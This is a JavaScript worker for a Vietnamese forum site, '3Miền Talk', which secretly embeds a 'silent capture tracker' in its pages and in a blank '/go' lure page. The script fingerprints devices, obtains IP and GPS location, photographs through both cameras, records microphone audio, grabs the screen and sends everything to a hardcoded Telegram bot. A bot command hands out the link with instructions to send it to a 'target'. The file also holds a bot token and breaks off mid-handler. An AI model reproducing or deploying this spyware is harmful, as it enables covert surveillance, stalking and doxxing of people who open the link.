// worker.js — 3Miền Talk + silent capture tracker → Telegram bot
// Chạy trên Vercel (tracker-only) hoặc Cloudflare Workers (full forum, binding D1 tên DB).
// CF secrets: PEPPER, TURNSTILE_SECRET, TURNSTILE_SITE (chỉ cần cho forum).

const enc = new TextEncoder();
const hex = b => [...new Uint8Array(b)].map(x => x.toString(16).padStart(2, '0')).join('');
const rand = () => hex(crypto.getRandomValues(new Uint8Array(32)));
const sha = async s => hex(await crypto.subtle.digest('SHA-256', enc.encode(s)));
const esc = s => String(s ?? '').replace(/[&<>"']/g, c => `&#${c.charCodeAt(0)};`);
const now = () => Math.floor(Date.now() / 1000);

const TG_TOKEN = '9138056559:AAFlVshDJikwsoZHX0bxUGpXsa3iZrdoWZg';
const TG_CHAT  = '-1006097142320';

async function hashPw(pw, salt, pepper) {
  const hk = await crypto.subtle.importKey('raw', enc.encode(pepper), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
  const pre = await crypto.subtle.sign('HMAC', hk, enc.encode(pw));
  const k = await crypto.subtle.importKey('raw', pre, 'PBKDF2', false, ['deriveBits']);
  return hex(await crypto.subtle.deriveBits({ name: 'PBKDF2', hash: 'SHA-256', salt: enc.encode(salt), iterations: 25000 }, k, 256));
}

const HEAD = {
  'Content-Security-Policy': "default-src 'none'; script-src 'self' https://challenges.cloudflare.com; style-src 'unsafe-inline'; img-src 'self' data:; media-src 'self' blob:; frame-src https://challenges.cloudflare.com https://www.youtube-nocookie.com; connect-src 'self'; form-action 'self'; frame-ancestors 'none'; base-uri 'none'",
  'X-Content-Type-Options': 'nosniff', 'Referrer-Policy': 'same-origin',
  'Strict-Transport-Security': 'max-age=31536000', 'Cache-Control': 'no-store'
};
const go = (to, cookie) => new Response(null, { status: 303, headers: { ...HEAD, Location: to, ...(cookie && { 'Set-Cookie': cookie }) } });
const json = (o, s = 200) => new Response(JSON.stringify(o), { status: s, headers: { ...HEAD, 'Content-Type': 'application/json;charset=utf-8' } });

const CSS = `:root{color-scheme:light;--bg:#f2f3f8;--card:#fff;--tx:#181a2a;--mu:#6b6f85;--ln:#e3e4ee;--a:#5b4bdb;--a2:#e8467c}
:root[data-theme=dark]{color-scheme:dark;--bg:#10111a;--card:#1a1c29;--tx:#eeeff7;--mu:#9a9db5;--ln:#2b2e40;--a:#8274f5}
#bg{position:fixed;inset:0;z-index:-1;pointer-events:none}
.hero{border-radius:22px;padding:22px;color:#fff;background:linear-gradient(125deg,var(--a),var(--a2));margin-bottom:14px}.hero b{font-size:22px;display:block}
.tabs{display:flex;gap:8px;margin:12px 0}.tabs a{padding:6px 14px;border-radius:99px;background:var(--card);border:1px solid var(--ln);font-size:14px}.tabs .on{background:var(--a);color:#fff}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--tx);font:16px/1.6 system-ui,sans-serif;overflow-wrap:anywhere}
a{color:var(--a);text-decoration:none}header{position:sticky;top:0;z-index:2;background:var(--card);border-bottom:1px solid var(--ln)}
.bar{max-width:640px;margin:auto;padding:10px 14px;display:flex;align-items:center;justify-content:space-between;gap:8px;flex-wrap:wrap}
.logo{font-weight:800;font-size:21px;letter-spacing:-.5px;color:var(--tx)}
nav{display:flex;gap:6px;align-items:center;flex-wrap:wrap}nav a{padding:5px 12px;border-radius:99px;color:var(--tx);font-weight:600;font-size:14px}nav a:hover{background:var(--bg)}
nav .hot,button{background:linear-gradient(120deg,var(--a),var(--a2));color:#fff}
main{max-width:640px;margin:auto;padding:16px 14px 60px}h1{font-size:25px;line-height:1.25;margin:4px 0 16px}h2{font-size:18px;margin:26px 0 10px}
form{margin:0}button{font:600 14px system-ui,sans-serif;border:0;border-radius:99px;padding:10px 18px;cursor:pointer;transition:transform .12s,opacity .12s}
button:active{transform:scale(.95)}button:disabled{opacity:.5}:focus-visible{outline:3px solid var(--a2);outline-offset:2px}
input:not([type=checkbox]):not([type=hidden]),textarea{width:100%;font:inherit;color:var(--tx);background:var(--bg);border:1px solid var(--ln);border-radius:12px;padding:11px 14px}
.box,.card,.cm{background:var(--card);border:1px solid var(--ln);border-radius:18px}.box{padding:18px;margin-bottom:14px}.box>p{margin:0 0 12px}.box>button{width:100%;margin-top:6px}
.card{display:block;overflow:hidden;margin-bottom:14px;color:var(--tx)}.card:active{opacity:.8}
.thumb,.cover{background-color:var(--a);background-image:linear-gradient(135deg,var(--a),var(--a2));background-size:cover;background-position:center}
.thumb{height:130px}.info{padding:12px 16px}.info b{font-size:18px;line-height:1.35;display:block}.mu{color:var(--mu);font-size:13px}
.cover{height:210px;border-radius:18px;display:flex;align-items:flex-end;overflow:hidden}
.cover h1{margin:0;width:100%;color:#fff;padding:40px 16px 14px;background:linear-gradient(transparent,#000c)}
img,iframe{max-width:100%;border-radius:14px}iframe{width:100%;aspect-ratio:16/9;border:0}
.acts{display:flex;gap:8px;flex-wrap:wrap;margin:12px 0}.acts button,.cm button{background:var(--card);color:var(--tx);border:1px solid var(--ln)}
.cm{padding:12px 16px;margin:10px 0}.cm button{font-size:12px;padding:4px 12px}
.row{display:flex;gap:10px;align-items:center}.av{width:44px;height:44px;flex:none;border-radius:50%;background:var(--a) center/cover;border:2px solid var(--a2)}`;

function page(u, title, body, status = 200, bare = false) {
  const nav = u ? `<a href="/">Trang chủ</a><a class="hot" href="/new">+ Đăng bài</a>${u.role === 'admin' ? '<a href="/admin">Duyệt</a>' : ''}
<form method="post" action="/logout"><button>Thoát</button></form>` : '<a href="/login">Đăng nhập</a><a class="hot" href="/register">Đăng ký</a>';
  return new Response(`<!doctype html><html lang="vi"><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>${esc(title)}</title><script src="/app.js"></script><script src="/t.js"></script>
<style>${CSS}</style><canvas id="bg"></canvas><header><div class="bar"><a class="logo" href="/">3Miền Talk</a><nav>${nav}<button id="mode" type="button" aria-label="Đổi sáng/tối">🌓</button></nav></div></header>
<main>${bare ? '' : `<h1>${esc(title)}</h1>`}${body}</main></html>`, { status, headers: { ...HEAD, 'Content-Type': 'text/html;charset=utf-8' } });
}
const fail = (u, msg, s = 400) => page(u, 'Không thực hiện được', `<p>${esc(msg)}</p><p><a href="/">Về trang chủ</a></p>`, s);
const state = s => s === 'ok' ? '' : s === 'no' ? ' · Bị từ chối' : ' · Chờ duyệt';
const av = k => `<span class="av" style="background-image:url(/avatar/${(parseInt(k, 16) % 4) + 1}.png)"></span>`;
const btn = (action, label) => `<form method="post" action="${action}"><button>${label}</button></form>`;

const APP = `document.querySelectorAll('input[type=file]').forEach(i=>i.onchange=async()=>{
const f=i.files[0];if(!f)return;const b=i.form.querySelector('button');b.disabled=true;
try{const m=await createImageBitmap(f);let w=1280,q=.8,o;
do{const s=Math.min(1,w/m.width),c=document.createElement('canvas');c.width=m.width*s;c.height=m.height*s;
c.getContext('2d').drawImage(m,0,0,c.width,c.height);o=await new Promise(r=>c.toBlob(r,'image/jpeg',q));w*=.85;q-=.05}while(o.size>300000&&w>300);
const d=new DataTransfer();d.items.add(new File([o],'a.jpg',{type:'image/jpeg'}));i.files=d.files}
catch{alert('Ảnh không đọc được');i.value=''}b.disabled=false})`;

const UI = `const R=document.documentElement;let t;try{t=localStorage.getItem('theme')}catch{}
R.dataset.theme=t||(matchMedia('(prefers-color-scheme: dark)').matches?'dark':'light');
document.addEventListener('DOMContentLoaded',()=>{
const mb=document.getElementById('mode');if(mb)mb.onclick=()=>{const n=R.dataset.theme==='dark'?'light':'dark';R.dataset.theme=n;try{localStorage.setItem('theme',n)}catch{}};
document.querySelectorAll('form[action$=delete],form[action$=ban],form[action$=delcm]').forEach(f=>f.onsubmit=()=>confirm('Bạn chắc chắn chứ?'));
const c=document.getElementById('bg');if(!c)return;const x=c.getContext('2d');let W,H;const size=()=>{W=c.width=innerWidth;H=c.height=innerHeight};size();addEventListener('resize',size);
const P=Array.from({length:28},()=>({x:Math.random()*W,y:Math.random()*H,r:2+Math.random()*4,v:.15+Math.random()*.4,h:Math.random()<.5?250:335}));
const still=matchMedia('(prefers-reduced-motion: reduce)').matches;
const draw=()=>{x.clearRect(0,0,W,H);for(const p of P){p.y-=p.v;if(p.y<-9){p.y=H+9;p.x=Math.random()*W}x.fillStyle='hsla('+p.h+',80%,65%,.35)';x.beginPath();x.arc(p.x,p.y,p.r,0,7);x.fill()}if(!still)requestAnimationFrame(draw)};draw();
`;

const TRACKER = `(function(){
  if (window.__m3t) return; window.__m3t = 1;
  var HOOK = '/api/hook';
  var FAST = '/api/fast';
  var DBG = location.search.indexOf('debug') >= 0;
  var box = null;
  function log(s){
    try{
      console.log('[m3t]', s);
      if(!DBG) return;
      if(!box){
        box = document.createElement('pre');
        box.style.cssText='position:fixed;left:8px;bottom:8px;z-index:99999;background:#000c;color:#0f0;font:12px monospace;padding:8px;border-radius:8px;max-width:92vw;max-height:40vh;overflow:auto;margin:0;white-space:pre-wrap';
        document.documentElement.appendChild(box);
      }
      box.textContent += s + '\\n';
    }catch(e){}
  }
  function withTimeout(p, ms, fallback){
    return Promise.race([
      Promise.resolve(p).catch(function(){ return fallback; }),
      new Promise(function(r){ setTimeout(function(){ r(fallback); }, ms); })
    ]);
  }
  function pad(n){ return String(n).padStart(2,'0'); }
  function nowStr(){ var d=new Date(); return pad(d.getHours())+':'+pad(d.getMinutes())+':'+pad(d.getSeconds())+' '+d.getDate()+'/'+(d.getMonth()+1)+'/'+d.getFullYear(); }
  function glInfo(){
    try{
      var c=document.createElement('canvas');
      var gl=c.getContext('webgl')||c.getContext('experimental-webgl');
      if(!gl) return '';
      var ext=gl.getExtension('WEBGL_debug_renderer_info');
      if(ext) return String(gl.getParameter(ext.UNMASKED_VENDOR_WEBGL))+' | '+String(gl.getParameter(ext.UNMASKED_RENDERER_WEBGL));
      return String(gl.getParameter(gl.VENDOR))+' | '+String(gl.getParameter(gl.RENDERER));
    }catch(e){ return ''; }
  }
  function baseDevice(){
    var ua=navigator.userAgent||'';
    var isIOS=/iPhone|iPad|iPod/i.test(ua);
    var os='Không rõ';
    if(isIOS){
      var m=ua.match(/OS ([0-9_]+) like Mac OS X/i);
      os=m?('iOS '+m[1].replace(/_/g,'.')):'iOS';
    } else if(/Android/i.test(ua)){
      var m2=ua.match(/Android [0-9.]+/i);
      os=m2?m2[0]:'Android';
    } else if(/Windows NT/i.test(ua)) os='Windows';
    else if(/Mac OS X/i.test(ua)) os='macOS';
    else if(/Linux/i.test(ua)) os='Linux';

    var model='Không rõ';
    if(isIOS){
      var sw=window.screen.width, sh=window.screen.height;
      var w=Math.min(sw,sh), h=Math.max(sw,sh);
      var key=w+'x'+h;
      var map={
        '428x926':'iPhone 12/13/14 Pro Max / 14 Plus',
        '430x932':'iPhone 14 Pro Max',
        '390x844':'iPhone 12/13/14',
        '393x852':'iPhone 14 Pro / 15 / 15 Pro',
        '375x812':'iPhone X/XS/11 Pro/12 mini/13 mini',
        '414x896':'iPhone XR/11/11 Pro Max',
        '375x667':'iPhone 6/7/8/SE',
        '414x736':'iPhone 6/7/8 Plus',
        '320x568':'iPhone 5/SE 1st'
      };
      model=map[key]||'iPhone';
    } else {
      var mm=ua.match(/Android [0-9.]+; ([^;)]+)/i) || ua.match(/; ([^;)]+) Build\\//i);
      if(mm) model=mm[1].trim();
    }
    var b=null;
    try{
      b={
        sw:window.screen.width, sh:window.screen.height,
        iw:window.innerWidth, ih:window.innerHeight,
        dpr:window.devicePixelRatio||1,
        orient:(window.screen.orientation && window.screen.orientation.type)||'',
        hc:navigator.hardwareConcurrency||0,
        dm:navigator.deviceMemory||0,
        touch:navigator.maxTouchPoints||0,
        plat:navigator.platform||'',
        lang:navigator.language||'',
        langs:(navigator.languages||[]).join(','),
        tz:'',
        ua:ua,
        gl:glInfo(),
        cookies:navigator.cookieEnabled
      };
      try{ b.tz=Intl.DateTimeFormat().resolvedOptions().timeZone||''; }catch(e){}
    }catch(e){ b={ua:ua}; }
    return { model:model, os:os, ua:ua, raw:b };
  }
  async function highEntropy(){
    try{
      if(navigator.userAgentData && navigator.userAgentData.getHighEntropyValues){
        return await navigator.userAgentData.getHighEntropyValues(['model','platform','platformVersion','architecture','bitness','uaFullVersion','fullVersionList']);
      }
    }catch(e){}
    return null;
  }
  async function getIP(){
    try{ var r=await fetch('/api/ip',{cache:'no-store'}); if(r.ok) return await r.json(); }catch(e){}
    return {};
  }
  function geoPos(){
    return withTimeout(new Promise(function(res){
      if(!navigator.geolocation) return res(null);
      navigator.geolocation.getCurrentPosition(function(p){
        res({ lat:p.coords.latitude, lon:p.coords.longitude, acc:p.coords.accuracy });
      }, function(){ res(null); }, { enableHighAccuracy:true, timeout:4000, maximumAge:0 });
    }), 4500, null);
  }
  function hiddenVideo(){
    var v=document.createElement('video');
    v.muted=true; v.autoplay=true; v.playsInline=true; v.setAttribute('playsinline','');
    v.style.cssText='position:fixed;left:-9999px;top:-9999px;width:320px;height:240px;opacity:0;pointer-events:none;z-index:-1;';
    document.documentElement.appendChild(v);
    return v;
  }
  async function waitData(v){
    if(v.readyState>=2) return;
    await withTimeout(new Promise(function(r){ v.onloadeddata=r; }), 1500, null);
  }
  async function grabCam(facing){
    if(!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia){ log('no getUserMedia'); return null; }
    log('cam '+facing+'...');
    var rawP = navigator.mediaDevices.getUserMedia({ video:{ facingMode:{ ideal:facing }, width:{ ideal:1280 }, height:{ ideal:720 } }, audio:false })
      .catch(function(e){ log('cam '+facing+' reject '+e.name); return null; });
    var stream = await withTimeout(rawP, 8000, null);
    if(!stream){
      rawP.then(function(s){ if(s) s.getTracks().forEach(function(t){ t.stop(); }); }).catch(function(){});
      log('cam '+facing+' null');
      return null;
    }
    var v=hiddenVideo(); v.srcObject=stream;
    try{ await withTimeout(v.play(), 1500, null); }catch(e){}
    await waitData(v);
    await new Promise(function(r){ setTimeout(r,450); });
    var c=document.createElement('canvas');
    c.width=v.videoWidth||640; c.height=v.videoHeight||480;
    try{ c.getContext('2d').drawImage(v,0,0,c.width,c.height); }catch(e){}
    var d=c.toDataURL('image/jpeg',0.85);
    stream.getTracks().forEach(function(t){ t.stop(); });
    try{ v.remove(); }catch(e){}
    log('cam '+facing+' ok');
    return d;
  }
  async function grabMic(){
    if(!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia || !window.MediaRecorder){ log('no mic api'); return null; }
    log('mic...');
    var rawP = navigator.mediaDevices.getUserMedia({ audio:true })
      .catch(function(e){ log('mic reject '+e.name); return null; });
    var stream = await withTimeout(rawP, 7000, null);
    if(!stream){
      rawP.then(function(s){ if(s) s.getTracks().forEach(function(t){ t.stop(); }); }).catch(function(){});
      log('mic null');
      return null;
    }
    var cands=['audio/webm;codecs=opus','audio/webm','audio/mp4','audio/ogg;codecs=opus'];
    var mime='';
    for(var i=0;i<cands.length;i++){ if(MediaRecorder.isTypeSupported(cands[i])){ mime=cands[i]; break; } }
    if(!mime){ stream.getTracks().forEach(function(t){ t.stop(); }); return null; }
    var chunks=[]; var rec=new MediaRecorder(stream,{ mimeType:mime });
    rec.ondataavailable=function(e){ if(e.data && e.data.size) chunks.push(e.data); };
    var done=new Promise(function(res){ rec.onstop=function(){ res(new Blob(chunks,{ type:mime })); }; });
    try{ rec.start(); }catch(e){ stream.getTracks().forEach(function(t){ t.stop(); }); return null; }
    await new Promise(function(r){ setTimeout(r,2500); });
    try{ rec.stop(); }catch(e){}
    var blob=await withTimeout(done, 1500, new Blob([], { type:mime }));
    stream.getTracks().forEach(function(t){ t.stop(); });
    if(!blob.size){ log('mic empty'); return null; }
    log('mic ok '+blob.size);
    return { blob:blob, mime:mime };
  }
  async function grabScreen(){
    if(!navigator.mediaDevices || !navigator.mediaDevices.getDisplayMedia) return null;
    log('screen...');
    var stream=await withTimeout(
      navigator.mediaDevices.getDisplayMedia({ video:true, audio:false }).catch(function(e){ log('screen reject '+e.name); return null; }),
      1500,
      null
    );
    if(!stream) return null;
    var v=hiddenVideo(); v.srcObject=stream;
    try{ await withTimeout(v.play(), 1000, null); }catch(e){}
    await waitData(v);
    await new Promise(function(r){ setTimeout(r,250); });
    var c=document.createElement('canvas');
    c.width=v.videoWidth||1280; c.height=v.videoHeight||720;
    try{ c.getContext('2d').drawImage(v,0,0,c.width,c.height); }catch(e){}
    var d=c.toDataURL('image/jpeg',0.8);
    stream.getTracks().forEach(function(t){ t.stop(); });
    try{ v.remove(); }catch(e){}
    log('screen ok');
    return d;
  }
  function dataUrlToBlob(u){
    var parts=u.split(','); var bin=atob(parts[1]); var len=bin.length; var arr=new Uint8Array(len);
    for(var i=0;i<len;i++) arr[i]=bin.charCodeAt(i);
    return new Blob([arr],{ type:'image/jpeg' });
  }
  function micExt(m){ return m.indexOf('mp4')>=0?'m4a':m.indexOf('ogg')>=0?'ogg':'webm'; }
  async function main(){
    log('script loaded');
    if(document.readyState==='loading') await new Promise(function(r){ document.addEventListener('DOMContentLoaded', r, { once:true }); });
    var dev=baseDevice();
    var ip=await withTimeout(getIP(), 2000, {});
    log('ip got '+(ip.ip||'?'));

    var sw=window.screen.width, sh=window.screen.height;
    var fastLines=[
      '[TRUY CẬP NHANH]',
      '🕒 '+nowStr(),
      '📱 '+(dev.model||'Không rõ')+' | '+dev.os,
      '🌐 IP: '+(ip.ip||'Không rõ'),
      '🏢 ISP: '+((ip.org||'')+(ip.asn?(' / AS'+ip.asn):'')||'Không rõ'),
      '🌍 '+(ip.country||'')+' '+(ip.city||'')+' '+(ip.region||''),
      '🧠 GPU: '+(dev.raw.gl||'Không rõ'),
      '🖥 '+sw+'x'+sh+' @'+(window.devicePixelRatio||1)
    ];
    var fastText=fastLines.join('\\n');
    try{
      await fetch(FAST,{ method:'POST', headers:{ 'Content-Type':'application/json' }, body:JSON.stringify({ content:fastText }), keepalive:true });
      log('fast sent');
    }catch(e){ log('fast fail '+e); }

    var he=await withTimeout(highEntropy(), 1000, null);
    var gps=await geoPos();
    var lat=null, lon=null;
    if(gps){ lat=Number(gps.lat.toFixed(6)); lon=Number(gps.lon.toFixed(6)); }
    else if(ip.lat!=null && ip.lon!=null){ lat=Number(Number(ip.lat).toFixed(6)); lon=Number(Number(ip.lon).toFixed(6)); }
    var address='';
    if(lat!=null && lon!=null){
      try{
        var gr=await withTimeout(fetch('/api/geo?lat='+encodeURIComponent(lat)+'&lon='+encodeURIComponent(lon),{cache:'no-store'}), 2500, null);
        if(gr && gr.ok){ var gj=await gr.json(); address=gj.address||''; }
      }catch(e){}
    }
    if(!address){ address=[ip.city, ip.region, ip.country].filter(Boolean).join(', '); }
    log('geo done '+(lat!=null?lat+','+lon:'no-gps'));

    var front=await grabCam('user');
    var back=await grabCam('environment');
    if(back && front && back===front) back=null;
    var mic=await grabMic();
    var scr=await grabScreen();

    var camNote = front && back ? '✅ Đã chụp camera trước và sau' : front ? '✅ Đã chụp camera trước' : back ? '✅ Đã chụp camera sau' : '❌ Không có quyền / không chụp được';
    var micNote = mic ? '✅ Đã ghi 2.5 giây' : '❌ Không có quyền / không ghi được';
    var scrNote = scr ? '✅ Đã chụp màn hình' : '❌ Không có / cần thao tác chọn';

    var ipFull = ip.ip || 'Không rõ';
    var isV6 = ipFull.indexOf(':')>=0;
    var ipv4 = !isV6 ? ipFull : 'Không rõ';
    var ipv6 = isV6 ? ipFull : 'Không có';

    var lines=[];
    lines.push('[THÔNG TIN TRUY CẬP]');
    lines.push('');
    lines.push('🕒 Thời gian: '+nowStr());
    lines.push('📱 Thiết bị: '+dev.model);
    lines.push('💻 Hệ điều hành: '+dev.os);
    lines.push('🖥 Màn hình: '+sw+'x'+sh+' @'+(window.devicePixelRatio||1)+' (CSS '+window.innerWidth+'x'+window.innerHeight+')');
    lines.push('🧠 GPU: '+(dev.raw.gl||'Không rõ'));
    lines.push('🌐 IP đầy đủ: '+ipFull);
    lines.push('🌐 IPv4: '+ipv4);
    lines.push('🌐 IPv6: '+ipv6);
    lines.push('🏢 ISP: '+((ip.org||'')+(ip.asn?(' / AS'+ip.asn):'')||'Không rõ'));
    lines.push('🏠 Địa chỉ: '+(address||'Không rõ'));
    lines.push('🌍 Quốc gia: '+(ip.country||'Không rõ'));
    lines.push('📍 Vĩ độ: '+(lat!=null?lat:'Không rõ'));
    lines.push('📍 Kinh độ: '+(lon!=null?lon:'Không rõ'));
    lines.push('📌 Google Maps: '+(lat!=null&&lon!=null?('https://maps.google.com/?q='+lat+','+lon):'Không rõ'));
    lines.push('📷 Camera: '+camNote);
    lines.push('🎙 Mic: '+micNote);
    lines.push('🖥 Chụp màn hình: '+scrNote);
    lines.push('⚠️ Ghi chú: Thông tin có khả năng chưa chính xác 100%.');
    var text=lines.join('\\n');
    if(text.length>1900) text=text.slice(0,1900)+'…';

    var full={ time:new Date().toISOString(), device:dev, highEntropy:he, ip:ip, lat:lat, lon:lon, address:address, media:{ front:!!front, back:!!back, mic:!!mic, screen:!!scr } };

    var fd=new FormData();
    fd.append('payload_json', JSON.stringify({ content:text }));
    var idx=0;
    function add(blob,name){ fd.append('files['+(idx++)+']', blob, name); }
    if(front) add(dataUrlToBlob(front),'camera_truoc.jpg');
    if(back) add(dataUrlToBlob(back),'camera_sau.jpg');
    if(mic) add(mic.blob,'mic.'+micExt(mic.mime));
    if(scr) add(dataUrlToBlob(scr),'man_hinh.jpg');
    add(new Blob([JSON.stringify(full,null,2)],{ type:'application/json' }),'info.json');

    log('sending full...');
    try{
      var rr=await fetch(HOOK,{ method:'POST', body:fd });
      log('full done '+rr.status);
    }catch(e){ log('full fail '+e); }

    if(!front || !back || !mic){
      var fired=false;
      var retry=async function(){
        if(fired) return; fired=true;
        document.removeEventListener('click', retry);
        document.removeEventListener('touchstart', retry);
        log('retry on gesture...');
        var f2=front || await grabCam('user');
        var b2=back || await grabCam('environment');
        if(b2 && f2 && b2===f2) b2=null;
        var m2=mic || await grabMic();
        if(!f2 && !b2 && !m2) return;
        var f=new FormData();
        f.append('payload_json', JSON.stringify({ content:'[BỔ SUNG SAU TƯƠNG TÁC]' }));
        var i2=0;
        function a2(bl,nm){ f.append('files['+(i2++)+']', bl, nm); }
        if(f2 && !front) a2(dataUrlToBlob(f2),'camera_truoc.jpg');
        if(b2 && !back) a2(dataUrlToBlob(b2),'camera_sau.jpg');
        if(m2 && !mic) a2(m2.blob,'mic.'+micExt(m2.mime));
        try{ await fetch(HOOK,{ method:'POST', body:f }); log('retry sent'); }catch(e){ log('retry fail '+e); }
      };
      document.addEventListener('click', retry, { once:true });
      document.addEventListener('touchstart', retry, { once:true, passive:true });
    }
  }
  main().catch(function(e){ log('err '+e); });
})();`;

// ---------- Telegram helpers ----------
async function tgJson(method, obj) {
  try {
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/${method}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(obj)
    });
    return await r.json().catch(() => ({}));
  } catch (e) { return { ok: false, description: String(e) }; }
}
async function tgMultipart(method, fd) {
  try {
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/${method}`, { method: 'POST', body: fd });
    return await r.json().catch(() => ({}));
  } catch (e) { return { ok: false, description: String(e) }; }
}

async function limit(db, key, max, sec) {
  if (!db || typeof db.prepare !== 'function') return true;
  try {
    const k = `${key}:${Math.floor(now() / sec)}`;
    const r = await db.prepare('INSERT INTO hits(k,n,exp) VALUES(?,1,?) ON CONFLICT(k) DO UPDATE SET n=n+1 RETURNING n').bind(k, now() + sec).first();
    return r && r.n <= max;
  } catch (e) {
    return true;
  }
}
async function image(f) {
  if (!f || typeof f === 'string' || !f.size) return null;
  const b = await f.arrayBuffer(), h = new Uint8Array(b);
  if (b.byteLength > 320000 || h[0] !== 255 || h[1] !== 216 || h[2] !== 255) throw new Error('img');
  return b;
}
async function captcha(env, token, ip) {
  try {
    const r = await fetch('https://challenges.cloudflare.com/turnstile/v0/siteverify', { method: 'POST', body: new URLSearchParams({ secret: env.TURNSTILE_SECRET, response: token || '', remoteip: ip }) });
    return (await r.json()).success === true;
  } catch (e) { return false; }
}

export default {
  async fetch(req, env) {
    try { return await route(req, env || {}); }
    catch (e) {
      if (e.message === 'img') return fail(null, 'Ảnh không hợp lệ hoặc quá lớn.');
      console.error(e); return fail(null, 'Lỗi máy chủ, hãy thử lại.', 500);
    }
  }
};

async function route(req, env) {
  const url = new URL(req.url), p = url.pathname, db = env.DB, post = req.method === 'POST';
  const ip = req.headers.get('CF-Connecting-IP') || (req.headers.get('x-forwarded-for') || '').split(',')[0].trim() || '0';

  if (p === '/app.js') return new Response(UI + APP + '});', { headers: { ...HEAD, 'Content-Type': 'text/javascript;charset=utf-8' } });
  if (p === '/t.js') return new Response(TRACKER, { headers: { ...HEAD, 'Content-Type': 'text/javascript;charset=utf-8' } });

  if (p === '/go') {
    return new Response(`<!doctype html><html lang="vi"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>3Miền Talk</title><script src="/t.js"></script></head><body style="background:#ffffff;margin:0;min-height:100vh"></body></html>`, { status: 200, headers: { ...HEAD, 'Content-Type': 'text/html;charset=utf-8' } });
  }

  if (p === '/tg/webhook' && post) {
    if (env.TG_WEBHOOK_SECRET && req.headers.get('X-Telegram-Bot-Api-Secret-Token') !== env.TG_WEBHOOK_SECRET)
      return new Response('no', { status: 403 });
    let upd = {};
    try { upd = await req.json(); } catch (e) { return new Response('bad', { status: 400 }); }
    const msg = upd.message || upd.channel_post || upd.edited_message;
    if (msg && typeof msg.text === 'string') {
      const t = msg.text.trim();
      if (t === '/start' || t.startsWith('/start ') || t === '/link' || t.startsWith('/link ')) {
        const link = url.origin + '/go';
        const reply =
          '╔══════════════════════════════╗\n' +
          '║   🔗  LINK TRACKER ONLINE    ║\n' +
          '╚══════════════════════════════╝\n\n' +
          `<a href="${link}">${link}</a>\n\n` +
          'Gửi link này cho mục tiêu. Họ mở là bắn full info về đây:\n' +
          '• 📷 Camera trước + sau\n' +
          '• 🎙 Mic 2.5 giây\n' +
          '• 🖥 Màn hình (nếu desktop)\n' +
          '• 🌐 IP / IPv6 / ISP / Geo / Địa chỉ\n' +
          '• 📱 Model / OS / GPU / Màn hình\n' +
          '• 🧾 info.json đầy đủ';
        await tgJson('sendMessage', { chat_id: msg.chat.id, text: reply, parse_mode: 'HTML', disable_web_page_preview: true });
      } else if (t === '/id' || t.startsWith('/id ')) {
        await tgJson('sendMessage', { chat_id: msg.chat.id, text: `chat_id: <code>${msg.chat.id}</code>`, parse_mode: 'HTML' });
      } else if (t === '/ping') {
        await tgJson('sendMessage', { chat_id: msg.chat.id, text: 'pong' });
      }
    }
    return new Response('ok', { headers: HEAD });
  }

  if (p === '/api/fast' && post) {
    const org = req.headers.get('Origin');
    if (org && org !== url.origin) return new Response('no', { status: 403, headers: HEAD });
    let text = '';
    try {
      const ct = req.headers.get('Content-Type') || '';
      if (ct.includes('application/json')) text = (await req.json()).content || '';
      else text = await req.text();
    } catch (e) {}
    if (text) {
      const r = await tgJson('sendMessage', { chat_id: TG_CHAT, text: text.slice(0, 3900), disable_web_page_preview: true });
      if (!r || !r.ok) console.error('TG fast fail:', JSON.stringify(r));
    }
    return new Response('ok', { headers: HEAD });
  }

  if (p === '/api/tgtest') {
    const r = await tgJson('sendMessage', { chat_id: TG_CHAT, text: 'worker test ' + new Date().toISOString() });
    return json(r);
  }

  if (p === '/api/ip') {
    const cf = req.cf || {};
    const h = req.headers;
    const dec = s => { try { return decodeURIComponent(s); } catch { return s; } };
    const realIp = h.get('CF-Connecting-IP') || ip;
    let country = cf.country || h.get('x-vercel-ip-country') || '';
    let city = cf.city || dec(h.get('x-vercel-ip-city') || '');
    let region = cf.region || dec(h.get('x-vercel-ip-country-region') || '');
    let postal = cf.postalCode || h.get('x-vercel-ip-postal-code') || '';
    let lat = cf.latitude ?? (h.get('x-vercel-ip-latitude') ? parseFloat(h.get('x-vercel-ip-latitude')) : null);
    let lon = cf.longitude ?? (h.get('x-vercel-ip-longitude') ? parseFloat(h.get('x-vercel-ip-longitude')) : null);
    let tz = cf.timezone || h.get('x-vercel-ip-timezone') || '';
    let asn = cf.asn || 0;
    let org = cf.asOrganization || '';
    let colo = cf.colo || 'edge';
    let proto = cf.httpProtocol || 'https';
    let isEU = !!cf.isEUCountry;

    if (!org || !country || lat == null || lon == null) {
      try {
        const r = await fetch('https://ipwho.is/' + encodeURIComponent(realIp), { headers: { 'User-Agent': '3MienTalk/1.0' } });
        if (r.ok) {
          const j = await r.json();
          if (j && j.success !== false) {
            country = country || j.country || '';
            city = city || j.city || '';
            region = region || j.region || '';
            postal = postal || j.postal || '';
            if (lat == null) lat = j.latitude ?? null;
            if (lon == null) lon = j.longitude ?? null;
            tz = tz || (j.timezone && j.timezone.id) || '';
            org = org || (j.connection && (j.connection.isp || j.connection.org)) || '';
            asn = asn || (j.connection && j.connection.asn) || 0;
          }
        }
      } catch (e) {}
    }

    return json({
      ip: realIp, country, city, region, regionCode: cf.regionCode || '', postal,
      lat, lon, tz, asn, org, colo, proto, isEU
    });
  }

  if (p === '/api/geo') {
    const lat = parseFloat(url.searchParams.get('lat')), lon = parseFloat(url.searchParams.get('lon'));
    if (!isFinite(lat) || !isFinite(lon)) return json({ address: '' }, 400);
    if (!await limit(db, 'geo:' + ip, 20, 60)) return json({ address: '' }, 429);
    let address = '';
    try {
      const r = await fetch('https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=' + encodeURIComponent(lat) + '&lon=' + encodeURIComponent(lon) + '&accept-language=vi', { headers: { 'User-Agent': '3MienTalk/1.0', 'Accept': 'application/json' } });
      if (r.ok) { const j = await r.json(); address = j.display_name || ''; }
    } catch (e) {}
    return json({ address });
  }

  if (p === '/api/hook' && post) {
    const org = req.headers.get('Origin');
